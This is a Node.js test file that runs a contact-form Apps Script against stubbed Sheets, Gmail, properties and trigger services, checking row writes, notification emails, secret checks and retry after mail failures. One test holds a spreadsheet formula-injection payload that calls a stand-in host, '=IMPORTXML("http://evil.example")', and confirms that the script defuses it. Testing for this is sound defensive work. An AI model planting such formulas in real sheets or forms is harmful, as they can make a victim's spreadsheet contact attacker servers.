/**
 * Runs docs/apps-script/Code.gs against a stubbed Apps Script runtime, so the
 * Sheet + Gmail logic can be asserted without deploying anything to Google.
 *
 *   npm run test:apps-script
 *
 * The stubs implement only what the script touches: a spreadsheet with a grid,
 * MailApp, PropertiesService, LockService, Utilities.formatDate, ContentService
 * and ScriptApp triggers. No network, no credentials, no dependencies.
 */
import fs from "node:fs";
import { fileURLToPath } from "node:url";

const SOURCE_PATH = fileURLToPath(new URL("../docs/apps-script/Code.gs", import.meta.url));
const SOURCE = fs.readFileSync(SOURCE_PATH, "utf8");

// --- assertions ------------------------------------------------------------
let passed = 0;
const failures = [];
function check(label, condition, detail) {
  if (condition) {
    passed++;
    console.log(`  ok   ${label}`);
  } else {
    failures.push(label + (detail ? ` — ${detail}` : ""));
    console.log(`  FAIL ${label}${detail ? ` — ${detail}` : ""}`);
  }
}

// --- spreadsheet stubs -----------------------------------------------------
class Range {
  constructor(matrix, sheet, row, col) {
    this.matrix = matrix;
    this.sheet = sheet;
    this.row = row;
    this.col = col;
  }
  getValues() {
    return this.matrix.map((row) => row.map((cell) => (cell === undefined ? "" : cell)));
  }
  getValue() {
    return this.matrix[0][0] ?? "";
  }
  setValue(value) {
    this.matrix[0][0] = value;
    return this;
  }
  setFontWeight() { return this; }
  setBackground() { return this; }
  setFontColor() { return this; }
  setNote() { return this; }
  setDataValidation(rule) {
    this.sheet.validations.push({ row: this.row, col: this.col, rule });
    return this;
  }
}

class Sheet {
  constructor(name) {
    this.name = name;
    this.cells = new Map(); // "r,c" (1-based) -> value
    this.maxRows = 1000;
    this.frozenRows = 0;
    this.validations = [];
    this.columnWidths = [];
  }
  getName() { return this.name; }
  getMaxRows() { return this.maxRows; }
  getLastRow() {
    let last = 0;
    for (const key of this.cells.keys()) last = Math.max(last, Number(key.split(",")[0]));
    return last;
  }
  appendRow(values) {
    const row = this.getLastRow() + 1;
    values.forEach((value, index) => this.cells.set(`${row},${index + 1}`, value));
    return this;
  }
  getRange(row, col, numRows = 1, numCols = 1) {
    if (row + numRows - 1 > this.maxRows) {
      throw new Error(`Range out of bounds: rows ${row}..${row + numRows - 1} of ${this.maxRows}`);
    }
    const matrix = [];
    for (let r = 0; r < numRows; r++) {
      const line = [];
      for (let c = 0; c < numCols; c++) {
        const key = `${row + r},${col + c}`;
        line.push(this.cells.has(key) ? this.cells.get(key) : "");
      }
      matrix.push(line);
    }
    const range = new Range(matrix, this, row, col);
    const originalSetValue = range.setValue.bind(range);
    range.setValue = (value) => {
      this.cells.set(`${row},${col}`, value);
      return originalSetValue(value);
    };
    return range;
  }
  setFrozenRows(n) { this.frozenRows = n; }
  setColumnWidths(start, count, width) { this.columnWidths.push([start, count, width]); }
}

class Spreadsheet {
  constructor(name, id) {
    this.name = name;
    this.id = id;
    this.tabs = [];
  }
  getId() { return this.id; }
  getSheetByName(name) { return this.tabs.find((t) => t.getName() === name) ?? null; }
  insertSheet(name) {
    const sheet = new Sheet(name);
    this.tabs.push(sheet);
    return sheet;
  }
}

function makeRuntime() {
  const state = {
    spreadsheets: [],
    active: null,
    properties: {},
    emails: [],
    failMail: false,
    triggers: [],
  };

  const SpreadsheetApp = {
    create(name) {
      const spreadsheet = new Spreadsheet(name, "stub-spreadsheet-id");
      state.spreadsheets.push(spreadsheet);
      state.active = spreadsheet;
      return spreadsheet;
    },
    openById(id) {
      return state.spreadsheets.find((s) => s.getId() === id) ?? null;
    },
    getActiveSpreadsheet() { return state.active; },
    newDataValidation() {
      const builder = {
        requireValueInList(list, showDropdown) {
          builder.list = list;
          builder.showDropdown = showDropdown;
          return builder;
        },
        setAllowInvalid() { return builder; },
        build() { return { type: "valueInList", list: builder.list }; },
      };
      return builder;
    },
  };

  const MailApp = {
    sendEmail(options) {
      if (state.failMail) throw new Error("Service invoked too many times: email");
      state.emails.push(options);
      return undefined;
    },
  };

  const PropertiesService = {
    getScriptProperties() {
      return {
        getProperty: (key) => state.properties[key] ?? null,
        setProperty: (key, value) => { state.properties[key] = value; },
      };
    },
  };

  const LockService = {
    getScriptLock() {
      return { tryLock: () => true, releaseLock: () => {} };
    },
  };

  const Utilities = {
    formatDate(date, timeZone, pattern) {
      const pad = (n) => String(n).padStart(2, "0");
      const months = ["Jan", "Feb", "Mar", "Apr", "May", "Jun", "Jul", "Aug", "Sep", "Oct", "Nov", "Dec"];
      const shifted = new Date(date.getTime() + 5.5 * 3600 * 1000); // IST, as configured
      return pattern
        .replace("dd", pad(shifted.getUTCDate()))
        .replace("MMM", months[shifted.getUTCMonth()])
        .replace("yyyy", shifted.getUTCFullYear())
        .replace("HH", pad(shifted.getUTCHours()))
        .replace("mm", pad(shifted.getUTCMinutes()));
    },
  };

  const ContentService = {
    MimeType: { JSON: "application/json" },
    createTextOutput(text) {
      return {
        mimeType: null,
        setMimeType(mime) { this.mimeType = mime; return this; },
        getContent() { return text; },
      };
    },
  };

  const Logger = { log: () => {} };

  const ScriptApp = {
    getProjectTriggers: () => state.triggers,
    newTrigger(handler) {
      return {
        timeBased() {
          return {
            everyHours() {
              return {
                create() {
                  state.triggers.push({ getHandlerFunction: () => handler });
                  return { getHandlerFunction: () => handler };
                },
              };
            },
          };
        },
      };
    },
  };

  const factory = new Function(
    "SpreadsheetApp",
    "MailApp",
    "PropertiesService",
    "LockService",
    "Utilities",
    "ContentService",
    "Logger",
    "ScriptApp",
    `${SOURCE}
     return { doPost, doGet, setupSheet, sendTestEnquiry, sendPendingEmails, createHourlyTrigger, CONFIG, HEADERS, COLUMNS };`,
  );

  const api = factory(
    SpreadsheetApp,
    MailApp,
    PropertiesService,
    LockService,
    Utilities,
    ContentService,
    Logger,
    ScriptApp,
  );

  return { api, state };
}

const post = (api, payload) =>
  JSON.parse(api.doPost({ postData: { contents: JSON.stringify(payload) } }).getContent());

const validEnquiry = {
  secret: "s3cret",
  submittedAt: "2026-10-06T09:00:00.000Z",
  name: "Priya Raman",
  email: "priya@example.com",
  company: "Acme Retail",
  service: "AI Automation",
  budget: "₹25k – ₹75k",
  message: "We want to automate invoice intake and monthly reporting.",
};

// ===========================================================================
console.log("\n1. first submission creates the sheet, writes the row and mails");
{
  const { api, state } = makeRuntime();
  api.CONFIG.secret = "s3cret";
  const result = post(api, validEnquiry);
  const sheet = state.active.getSheetByName("Enquiries");
  const headers = sheet.getRange(1, 1, 1, api.HEADERS.length).getValues()[0];

  check("responds ok", result.ok === true, JSON.stringify(result));
  check("row number reported", result.row === 2, String(result.row));
  check("email reported as sent", result.emailed === true);
  check("header row matches HEADERS", JSON.stringify(headers) === JSON.stringify(api.HEADERS));
  check("header row frozen", sheet.frozenRows === 1);
  check("Status column has a dropdown", sheet.validations.length === 1);
  check("one email sent", state.emails.length === 1);

  const row = sheet.getRange(2, 1, 1, api.HEADERS.length).getValues()[0];
  check("received timestamp formatted", /^\d{2} \w{3} \d{4}, \d{2}:\d{2}$/.test(row[0]), row[0]);
  check("name column", row[1] === "Priya Raman", row[1]);
  check("email column", row[2] === "priya@example.com", row[2]);
  check("company column", row[3] === "Acme Retail", row[3]);
  check("needs column", row[4] === "AI Automation", row[4]);
  check("budget column keeps the rupee sign", row[5] === "₹25k – ₹75k", row[5]);
  check("message column", row[6].startsWith("We want to automate"), row[6]);
  check("email sent stamped", String(row[7]).startsWith("Yes"), String(row[7]));
  check("status defaults to New", row[8] === "New", row[8]);

  const mail = state.emails[0];
  check("mail goes to the configured inbox", mail.to === api.CONFIG.notifyTo, mail.to);
  check("reply-to is the enquirer", mail.replyTo === "priya@example.com", mail.replyTo);
  check("subject names the lead", mail.subject === "New enquiry — Priya Raman (Acme Retail)", mail.subject);
  check("html body carries the message", mail.htmlBody.includes("automate invoice intake"));
  check("plain body carries the message", mail.body.includes("automate invoice intake"));
  check("brief is not double-escaped", mail.htmlBody.includes("₹25k – ₹75k"));
}

console.log("\n2. second submission appends below the first");
{
  const { api, state } = makeRuntime();
  api.CONFIG.secret = "";
  post(api, validEnquiry);
  const result = post(api, { ...validEnquiry, name: "Arun Kumar", email: "arun@example.com" });
  const sheet = state.active.getSheetByName("Enquiries");
  check("second row is row 3", result.row === 3, String(result.row));
  check("headers not duplicated", sheet.getLastRow() === 3, String(sheet.getLastRow()));
  check("first row untouched", sheet.getRange(2, 2).getValues()[0][0] === "Priya Raman");
  check("two emails sent", state.emails.length === 2);
}

console.log("\n3. security and validation");
{
  const { api, state } = makeRuntime();
  api.CONFIG.secret = "s3cret";
  const wrong = post(api, { ...validEnquiry, secret: "guess" });
  check("wrong secret rejected", wrong.ok === false && wrong.error === "unauthorized", JSON.stringify(wrong));
  // A rejected request returns before the sheet is touched, so nothing is created.
  const rejectedTab = state.active ? state.active.getSheetByName("Enquiries") : null;
  check("nothing persisted for a rejected secret", !state.active || !rejectedTab || rejectedTab.getLastRow() === 0);
  check("no email sent for a rejected secret", state.emails.length === 0);

  const missing = post(api, { secret: "s3cret", name: "Only A Name" });
  check("missing fields reported", missing.ok === false && missing.error.includes("email"), JSON.stringify(missing));

  const empty = api.doPost({});
  check("empty body is an error, not a crash", JSON.parse(empty.getContent()).ok === false);
}

console.log("\n4. spreadsheet formula injection is defused");
{
  const { api, state } = makeRuntime();
  api.CONFIG.secret = "s3cret";
  post(api, {
    ...validEnquiry,
    name: '=IMPORTXML("http://evil.example")',
    message: "=SUM(A1:A9) please run this",
  });
  const row = state.active.getSheetByName("Enquiries").getRange(2, 1, 1, api.HEADERS.length).getValues()[0];
  check("name neutralised with an apostrophe", row[1].startsWith("'="), row[1]);
  check("message neutralised with an apostrophe", row[6].startsWith("'="), row[6]);
}

console.log("\n5. a Gmail outage never loses an enquiry");
{
  const { api, state } = makeRuntime();
  api.CONFIG.secret = "s3cret";
  state.failMail = true;
  const result = post(api, validEnquiry);
  const row = state.active.getSheetByName("Enquiries").getRange(2, 1, 1, api.HEADERS.length).getValues()[0];

  check("submission still accepted", result.ok === true, JSON.stringify(result));
  check("reports the mail as unsent", result.emailed === false);
  check("row still written", row[1] === "Priya Raman");
  check("failure recorded in the sheet", String(row[7]).startsWith("FAILED"), String(row[7]));

  state.failMail = false;
  const catchUp = JSON.parse(api.sendPendingEmails().getContent());
  check("catch-up mailer finds the pending row", catchUp.sent === 1, JSON.stringify(catchUp));
  const after = state.active.getSheetByName("Enquiries").getRange(2, 1, 1, api.HEADERS.length).getValues()[0];
  check("catch-up stamps the row as sent", String(after[7]).startsWith("Yes"), String(after[7]));

  const again = JSON.parse(api.sendPendingEmails().getContent());
  check("second catch-up run sends nothing", again.sent === 0 && again.pending === 0, JSON.stringify(again));
  check("only one retry email was sent", state.emails.length === 1);
}

console.log("\n6. health check, setup task and trigger");
{
  const { api, state } = makeRuntime();
  api.CONFIG.secret = "s3cret";
  const health = JSON.parse(api.doGet().getContent());
  check("health check ready", health.ok === true && health.ready === true, JSON.stringify(health));
  check("health check hides the addresses", !JSON.stringify(health).includes("@"), JSON.stringify(health));

  const setup = JSON.parse(api.setupSheet().getContent());
  check("setupSheet reports the tab", setup.ok === true && setup.sheet === "Enquiries", JSON.stringify(setup));
  check("setupSheet is safe to re-run", JSON.parse(api.setupSheet().getContent()).ok === true);

  const test = JSON.parse(api.sendTestEnquiry().getContent());
  check("editor test writes a row", test.ok === true && test.row === 2, JSON.stringify(test));
  check("editor test sends an email", state.emails.length === 1 && state.emails[0].subject.includes("Test Enquiry"));

  check("returns JSON mime type", api.doGet().mimeType === "application/json");
  api.createHourlyTrigger();
  check("hourly trigger installed once", state.triggers.length === 1);
  api.createHourlyTrigger();
  check("re-running does not duplicate the trigger", state.triggers.length === 1);
}

// --- show the sheet this script produces ------------------------------------
console.log("\nThe sheet these submissions produced (headers written by the script itself):\n");
{
  const { api, state } = makeRuntime();
  api.CONFIG.secret = "s3cret";
  post(api, validEnquiry);
  post(api, { ...validEnquiry, name: "Arun Kumar", email: "arun@example.com", company: "Royal Samsons" });
  state.failMail = true;
  post(api, { ...validEnquiry, name: "Meena Iyer", email: "meena@example.com", company: "" });
  state.failMail = false;

  const sheet = state.active.getSheetByName("Enquiries");
  const grid = sheet.getRange(1, 1, sheet.getLastRow(), api.HEADERS.length).getValues();
  const widths = api.HEADERS.map((_, col) =>
    Math.max(...grid.map((row) => String(row[col] ?? "").length)),
  );
  const line = widths.map((w) => "-".repeat(w)).join("-+-");
  grid.forEach((row, index) => {
    console.log(
      row
        .map((cell, col) => {
          const text = String(cell ?? "");
          const shown = text.length > 46 ? text.slice(0, 43) + "…" : text;
          return shown.padEnd(col === widths.length - 1 ? widths[col] : Math.max(widths[col], shown.length));
        })
        .join(" | "),
    );
    if (index === 0) console.log(line);
  });
  console.log("\nRow 4 is the one that failed to mail — run sendPendingEmails() and it flips to Yes.\n");
}

console.log(`${passed} passed, ${failures.length} failed`);
if (failures.length) {
  console.log("failures:\n" + failures.map((f) => `  - ${f}`).join("\n"));
  process.exit(1);
}
